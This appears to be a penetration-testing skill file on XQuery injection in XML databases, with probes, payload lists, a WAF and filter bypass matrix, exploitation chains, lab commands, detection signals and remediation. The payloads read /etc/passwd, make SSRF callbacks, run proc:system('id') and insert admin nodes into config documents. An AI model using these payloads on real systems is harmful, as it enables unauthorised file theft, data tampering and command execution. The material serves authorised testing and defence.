---
name: xquery-injection
category: vulnerabilities
aliases: ["xquery", "xquery_injection", "xml_database_injection"]
description: XQuery injection in XML databases, search APIs, and document stores
depends_on: []
---

# XQuery Injection

XQuery is a functional query language for XML. It is more expressive than
XPath: FLWOR expressions, functions, modules, and update operations. An
injection can read files, call HTTP endpoints, traverse collections, and
modify documents. The parser is the XML database or the XQuery engine; the
sink is whatever module the engine exposes.

## When This Applies

Use this file when any of these are true:

- The target exposes an XQuery endpoint, a search API, or a query parameter.
- The stack includes BaseX, eXist-db, MarkLogic, Saxon, or a custom XQuery
  service.
- A document store lets users filter by an XQuery expression.
- A report or a search feature builds a query string from user input.
- The application accepts XML and returns XML from a query.
- An admin console exposes a query box.

## Mechanics and Parser Model

A query:

```xquery
for $u in doc('/users.xml')//user
where $u/name = 'alice'
return $u/email
```

Injection points:

1. **String literal.** The value lands inside a quoted string.
2. **Expression.** The whole expression or a fragment is user-controlled.
3. **Function argument.** The value becomes a `doc()` or `collection()` path.
4. **Update expression.** The value reaches `insert`, `delete`, `replace`, or
   `rename`.

Capabilities by function:

| Function | Capability | Engine |
| --- | --- | --- |
| `doc('file:///...')` | File read | Most |
| `doc('http://...')` | SSRF | Most |
| `collection('/path')` | Directory or DB read | Most |
| `unparsed-text()` | Text file read | Saxon, BaseX |
| `util:http-request()` | HTTP request | BaseX |
| `http:send-request()` | HTTP request | eXist-db |
| `xdmp:http-get()` | HTTP request | MarkLogic |
| `xdmp:eval()` | Dynamic evaluation | MarkLogic |
| `proc:system()` | Command execution | BaseX (module dependent) |
| `insert node` | Document write | Update facility |

XQuery is case-sensitive and strongly typed. A payload that works in XPath
may not parse; use the engine's error text to adjust.

Modules are the escalation path. A built-in `doc()` is enough for file read
and SSRF; an HTTP or system module adds request control and command
execution. Module availability is the first thing to map after the engine.

The update facility turns a read into a write. Even without `proc:system`, an
`insert node` into a config document can change behavior. Test updates only
on a test document.

The type system is a signal. A query that expects a node sequence rejects a
string payload with a type error; a query that expects a string accepts it.
Send both and read the error. The error often names the expected type and the
function, which tells you the injection context.

## Target Signals

- An endpoint accepts `query`, `xquery`, `q`, `filter`, or `search`.
- Error text names `BaseX`, `eXist`, `MarkLogic`, `Saxon`, or `XQuery`.
- The response is XML with a query plan or a collection name.
- A search page returns results from a document store.
- The app exposes an admin query console.
- A `doc()` or `collection()` path appears in the error.

## Probes

Use a test collection and a test document. Do not read production data.

| Probe | Input | Control | What it proves |
| --- | --- | --- | --- |
| Arithmetic | `1+1` | `2` text | Expressions are evaluated |
| String break | `' or 1=1 or '` | normal term | The literal is injectable |
| File read | `doc('file:///etc/hostname')` | static text | `doc()` reads files |
| SSRF | `doc('http://oob/')` | static text | `doc()` makes requests |
| Collection | `collection('/')` | own collection | The engine lists collections |
| Text read | `unparsed-text('file:///etc/passwd')` | literal | Saxon/BaseX text read |
| HTTP module | `util:http-request('http://oob/')` | literal | BaseX HTTP is enabled |
| Update | `insert node <x/> into doc('/x')` | read-only | The update facility is on |
| Error | an invalid path | valid path | The error leaks paths |
| Boundary | `collection('../other')` | own collection | Path traversal |

A result of `2` proves evaluation. A file read or a callback proves the
ceiling.

Test plan:

1. Identify the engine and the query endpoint.
2. Send `1+1` and a literal control.
3. Send a quote and a boolean condition.
4. Try `doc('file:///...')` with a canary.
5. Try `doc('http://oob/')` and check the collector.
6. Test one boundary path and stop.

## Payload Variants

```xquery
1+1
' or 1=1 or '
" or 1=1 or "
doc('file:///etc/passwd')
doc('http://oob.example/')
collection('/')
unparsed-text('file:///etc/passwd')
util:http-request('http://oob.example/')
http:send-request(<http:request method="get" href="http://oob.example/"/>)
xdmp:http-get('http://oob.example/')
xdmp:eval('1+1')
proc:system('id')
```

Blind:

```xquery
count(collection('/'))
substring(doc('/users.xml')//user[1]/name,1,1) = 'a'
string-length(doc('/users.xml')//user[1]/name)
```

Update:

```xquery
insert node <admin>true</admin> into doc('/config.xml')/config
delete node doc('/config.xml')/config/user
replace value of node doc('/config.xml')/config/mode with 'debug'
```

Encoded and parser variants:

- XML entity encoding for `<`, `>`, `&`.
- A comment `(: ... :)` to break a query.
- A string literal with the other quote style.
- A path with `..` to escape a collection.

## Deployment Matrix

| Engine | `doc()` | HTTP | Update | Practical difference |
| --- | --- | --- | --- | --- |
| BaseX | Yes | `util:http-request` | Yes | Modules are often enabled |
| eXist-db | Yes | `http:send-request` | Yes | Admin console may be public |
| MarkLogic | Yes | `xdmp:http-get` | Yes | `xdmp:eval` is powerful |
| Saxon | Yes | No native | No | `doc()` and `unparsed-text` |
| Custom | Depends | Depends | Depends | The most likely to miss a check |

## Proof Minimum

A triager accepts this class only with:

1. The exact query or parameter.
2. A control query with a literal value.
3. The result: `2`, file content, callback, or a changed document.
4. The engine and version, if visible.
5. The injection context: string, expression, function arg, or update.
6. For write, the before and after document.

An arithmetic result is the first proof; the ceiling is the module set.

## False-Positive Traps

- **The value is bound.** A variable or a parameter is data, not code.
- **The engine is read-only.** `doc()` works but update is disabled.
- **The module is disabled.** `util:http-request` is not available.
- **The path is sanitized.** `..` and absolute paths are rejected.
- **The error is generic.** A parser error does not prove file read.
- **The result is cached.** A repeated query may not re-execute.
- **The engine is a static report.** The query is fixed and the user value
  is bound.
- **The collection is empty.** A successful query returns no data; the
  injection is still real, but the impact is lower.

## Impact Ceiling

This class reaches:

- Local file read through `doc()` or `unparsed-text()`.
- SSRF through `doc('http://...')` or an HTTP module.
- Collection and document enumeration.
- Document modification through the update facility.
- Command execution when `proc:system` or an equivalent is enabled.

It does not always reach RCE. The module configuration decides the ceiling.

Severity depends on the module and the user. A read-only `doc()` on a public
XML file is low; a database user that can read tenant collections is high; a
system module is critical. State the engine, the module, and the data.

A query that only returns `2` is a proof of evaluation, not impact. Pair it
with a read or a write before claiming a high severity.

## Chains

- **File read -> secret use.** Read a config or a key, then use it.
- **SSRF -> internal service.** The query reaches an admin endpoint.
- **Collection enumeration -> PII.** List documents, then read one.
- **Update -> config change.** Insert an admin node, then use the feature.
- **Command -> host pivot.** Only when the module is enabled.
- **Collection traversal -> tenant data.** A `..` path escapes the tenant
  collection and reads another tenant's documents.

## Blind and Error-Based Techniques

Not every query reflects its result. Three fallbacks:

- **Error-based.** An invalid path or a type error returns the engine's
  message, sometimes with the collection name or the file path. Use a syntax
  error near the payload to confirm parsing.
- **Boolean.** A condition that returns an empty sequence versus a result is
  an oracle. `count(collection('/')) > 0` is a simple test.
- **Timing.** A `doc()` to a slow host or a large collection scan changes the
  response time. Repeat with a control host.
- **Out-of-band.** A `doc('http://oob/')` or an HTTP module is the cleanest
  blind proof. The callback carries the token.

For blind extraction, use `substring()` and `string-length()` against a
known document; do not enumerate the whole store.

## Real-World Case Shapes

- **Search API.** A product search builds an XQuery string from a `q`
  parameter. The query reads a collection and returns XML. A quote breaks
  out and `doc()` reads a config.
- **Report generator.** A report service queries an XML database with a
  user-supplied filter. The filter is concatenated into a `where` clause.
- **Admin console.** A BaseX or eXist admin UI is exposed on a staging host
  with default credentials. The query box is the injection point.
- **Multi-tenant store.** A tenant ID is interpolated into a collection path.
  A `..` escapes to another tenant's collection.
- **Update endpoint.** A workflow updates a document with a user-supplied
  fragment. The update facility is enabled for the service user.

The common thread is string-built query text with a privileged engine user.
The fix is external variables and a read-only, collection-scoped user.

## Bypass Matrix

| Control | Bypass | Note |
| --- | --- | --- |
| Blocks `doc(` | Use `collection()` or `unparsed-text()` | Different function |
| Blocks `http://` | Use `file://` or a redirect | File read is enough |
| Blocks absolute paths | Use `..` from a known collection | Path traversal |
| Escapes quotes | Use the other quote style or a comment | `(: ... :)` |
| Read-only user | Use the update facility only if granted | Check the role |
| Module allowlist | Use a built-in function, not a module | `doc()` is built in |
| WAF keyword | Encode or split the keyword | Engine parses after decoding |

## Processor Version Notes

- BaseX enables many modules by default; `util:http-request` and `proc:system`
  depend on the distribution and the permission file.
- eXist-db has `http:send-request` and `xmldb:` modules; the REST endpoint may
  accept XQuery directly.
- MarkLogic exposes `xdmp:http-get`, `xdmp:document-get`, and `xdmp:eval` to
  users with the right privileges.
- Saxon HE supports `doc()` and `unparsed-text()` but not the database
  modules.
- A custom engine may implement only a subset; the error text tells you.

## Disclosed Anchors

- CWE-74: Improper Neutralization of Special Elements in Output.
- CWE-643: Improper Neutralization of Data within XPath Expressions
  (adjacent).
- CWE-918: Server-Side Request Forgery.
- BaseX, eXist-db, and MarkLogic security documentation: module permissions.

No public program report with a verifiable id was available when this file was
written. The probes and proof patterns are practitioner experience.

## Failure Modes

- **Bound variables.** The input is a value, not a query fragment.
- **Read-only user.** `doc()` works; update is denied.
- **Module allowlist.** HTTP and system modules are disabled.
- **Sandbox.** File and network access are restricted.
- **WAF.** Query keywords are blocked; encoded forms may pass.
- **Rate limit.** Large queries are throttled.
- **Query timeout.** The engine stops a long scan; the bug is bounded.
- **Permission file.** BaseX or eXist denies the module to the query user.
- **Read-only mount.** `doc()` can read the file but not write it.
- **Collection isolation.** The user is scoped to one collection and `..` is
  rejected.

## When Not to Use

- The input is bound as an XQuery variable and never concatenated.
- The engine is read-only and no HTTP module is enabled.
- The target has no XML database or query endpoint.
- The program excludes file-read or SSRF testing.
- The only query is a static report with no user input.
- The engine has no modules and `doc()` is disabled.
- The query user is read-only and scoped to one collection.
- The engine has no HTTP module and no update permission.
- The query is built with external variables and no string concatenation.
- The engine is a static report service with a fixed query and no user
  filter.

## Tooling and Lab Setup

Create a test collection with two documents and a canary:

```bash
# BaseX: create a database from a directory
basex -c "CREATE DB test /tmp/xml"
basex -q "collection('test')"
```

```xml
<!-- /tmp/xml/users.xml -->
<users><user><name>alice</name></user></users>
```

Use a local HTTP collector for `doc('http://...')` and a file with a unique
string for `doc('file://...')`. Record the engine version and the module
list before testing.


```bash
# BaseX
basex -q "doc('file:///etc/hostname')"

# eXist-db
curl -u admin: -X POST "http://localhost:8080/exist/rest/db" \
  -H "Content-Type: application/xquery" \
  --data "doc('file:///etc/hostname')"

# Saxon
java -cp saxon-he.jar net.sf.saxon.Query -q:"doc('file:///etc/hostname')"

# MarkLogic (with a test app server)
curl -X POST "http://localhost:8000/v1/eval" \
  -H "Content-Type: application/xquery" \
  --data "xdmp:http-get('http://oob.example/')"
```

Build a test collection with a canary document. Record which modules are
enabled; the same query fails differently on each engine.

## Detection Engineering

- Query text containing `doc(`, `collection(`, `unparsed-text(`, or an HTTP
  module.
- A query user that suddenly reads a new collection or a file path.
- Outbound HTTP from the database host.
- A document write outside the application's collection.
- Error text with a filesystem path or a module name.
- A query that reads a collection the user never accessed before.
- A query plan that changes after a user-supplied filter.
- A database user that starts a new outbound connection.
- A query that includes a filesystem path or a URL in the text.
- A collection name from another tenant in the query log.

## Remediation

- Bind values as external variables; never concatenate query text.
- Disable `doc()`, `collection()`, and HTTP modules for untrusted users.
- Run queries with a read-only user and a collection allowlist.
- Separate the query service from the data service.
- Audit module permissions after every upgrade.
- Log the query text and the bound variables separately; a parameterized
  query has no injection.
- Alert on `doc(`, `collection(`, and HTTP modules from end-user sessions.
- Give each tenant its own database or collection and a user scoped to it.
- Disable the update facility for read-only report users.
- Treat the query text as code: a parameterized query with external variables
  is the only reliable control.
- Review module permissions after every engine upgrade; defaults change.

## Operator Checklist

1. Identify the engine and the query endpoint.
2. Send `1+1`; confirm evaluation.
3. Try `doc('file:///...')` with a canary.
4. Try `doc('http://oob/')`; check the collector.
5. Test collection enumeration.
6. Test the update facility only on a test document.
7. Record the engine, version, and module set.
8. Test a `..` path against the collection boundary.
9. Stop at the first ceiling; do not enumerate the store.
10. Record the exact query and the response bytes.
